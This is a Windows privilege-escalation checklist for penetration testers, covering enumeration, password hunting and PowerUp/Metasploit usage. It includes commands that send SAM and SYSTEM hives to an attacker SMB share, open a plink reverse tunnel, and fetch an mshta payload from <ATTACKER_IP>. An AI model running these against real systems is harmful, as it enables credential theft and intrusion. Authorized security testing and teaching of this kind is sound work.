# Windows PrivEsc Checklist

## Identity and Host

```powershell
whoami
whoami /all
hostname
systeminfo
```

```powershell
net user
net localgroup
net localgroup administrators
```

## Services

```powershell
sc query state= all
wmic service get name,displayname,pathname,startmode
```

Review:

* Unquoted service paths
* Writable service binaries
* Weak service permissions
* Weak registry permissions
* Service accounts with excessive privileges

## Scheduled Tasks and Autoruns

```powershell
schtasks /query /fo LIST /v
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
```

Look for writable scripts, binaries, or task definitions.

## Credentials and Secrets

```powershell
cmdkey /list
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
```

Use [SMB credential extraction](../services/smb.md#credential-harvesting) only with authorization.

## Patch Level

```powershell
wmic qfe get HotFixID,InstalledOn
systeminfo
```

Correlate missing patches with the Windows build and exposed services. Do not run a kernel exploit without confirming the target is vulnerable.

## Automation

Common options include WinPEAS, PowerUp, and Seatbelt. Treat automated output as leads, not findings.

## Notes

* Record the original state before changing a service, task, or permission.
* Prefer a reversible test.
* Clean up uploaded binaries and configuration changes where authorized.

## LOLBAS & Resources

- **LOLBAS**: <https://lolbas-project.github.io/>
- **WinPEAS**: <https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS> (requires .NET 4.0+)
- **PowerUp.ps1**: <https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1>
- **Windows Kernel Exploits**: <https://github.com/SecWiki/windows-kernel-exploits>
- **PayloadsAllTheThings (Windows)**: <https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md>

## Initial Enumeration

### System & Patches

```cmd
systeminfo
systeminfo | findstr /b /c:"OS Name" /c:"OS Version" /c:"System Type"
wmic qfe
wmic qfe get Caption,Description,HotFixID,InstalledOn
wmic logicaldisk get caption,description,providername
```

### User, Privileges & Groups

```cmd
whoami
whoami /priv
whoami /groups
whoami /all
net user
net user Administrator
net localgroup
net localgroup administrators
```

### Network, AV & Firewall

```cmd
ipconfig /all
arp -a
route print
netstat -ano
sc query windefend
sc queryex type= service
netsh advfirewall firewall dump
netsh firewall show state
netsh firewall show config
```

### Port Forwarding (Internal-Only Services)

```cmd
plink.exe -l root -pw <PASSWORD> <ATTACKER_IP> -R 8080:127.0.0.1:8080
```

In Meterpreter:

```text
portfwd add -l 3306 -p 3306 -r <TARGET_IP>
```

## Cleartext Passwords & Configs

```cmd
findstr /si password *.txt *.xml *.ini
dir /s *pass* == *cred* == *vnc* == *.config*
findstr /spin "password" *.*
```

Common files:
- `C:\sysprep.inf`
- `C:\sysprep\sysprep.xml`
- `C:\unattend.xml`
- `%WINDIR%\Panther\Unattend\Unattended.xml`
- `%WINDIR%\Panther\Unattended.xml`

Registry queries:

```cmd
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon"
reg query "HKLM\SYSTEM\Current\ControlSet\Services\SNMP"
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions"
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
```

Decode Base64 password from `Unattend.xml`:

```powershell
$password = '<BASE64_PASSWORD>'
[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($password))
runas.exe /user:administrator cmd
```

## Automated Enumeration Tools

### PowerUp.ps1

```powershell
powershell -ep bypass
. .\PowerUp.ps1
Invoke-AllChecks
Invoke-PrivescAudit
```

In Meterpreter:

```text
upload /root/PowerSploit/Privesc/PowerUp.ps1
load powershell
powershell_shell
.\PowerUp.ps1
Invoke-AllChecks
```

### PrivescCheck.ps1

```powershell
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
```

### Metasploit `local_exploit_suggester` & `getsystem`

```text
getsystem
run post/multi/recon/local_exploit_suggester
```

### Windows Exploit Suggester

```bash
./windows-exploit-suggester.py --update
./windows-exploit-suggester.py --database <YYYY-MM-DD>-mssb.xlsx --systeminfo systeminfo.txt
```

## Abusing `SeBackupPrivilege` (Backup Operators)

If `whoami /priv` shows `SeBackupPrivilege`:

### Local `reg save` (Elevated Prompt)

```cmd
reg save HKLM\SAM C:\Users\<USERNAME>\Desktop\sam.save
reg save HKLM\SYSTEM C:\Users\<USERNAME>\Desktop\system.save
```

### Remote `impacket-reg` + `impacket-smbserver`

```bash
# 1. Start SMB server on attacker machine
impacket-smbserver share $(pwd) -smb2support

# 2. Save SAM & SYSTEM hives directly to attacker share
impacket-reg '<USER>:<PASS>'@<TARGET_IP> save -keyName 'HKLM\SAM' -o '\\<ATTACKER_IP>\share'
impacket-reg '<USER>:<PASS>'@<TARGET_IP> save -keyName 'HKLM\SYSTEM' -o '\\<ATTACKER_IP>\share'

# 3. Dump hashes locally
impacket-secretsdump -sam sam.save -system system.save LOCAL
```

## Metasploit `hta_server`

```text
use exploit/windows/misc/hta_server
exploit
```

On target:

```cmd
mshta.exe http://<ATTACKER_IP>:8080/<PAYLOAD>.hta
```

## Kernel Exploits (Last Resort)

- `Kitrap0d`: <https://seclists.org/fulldisclosure/2010/Jan/341>
- `MS10-059`: <https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS10-059>
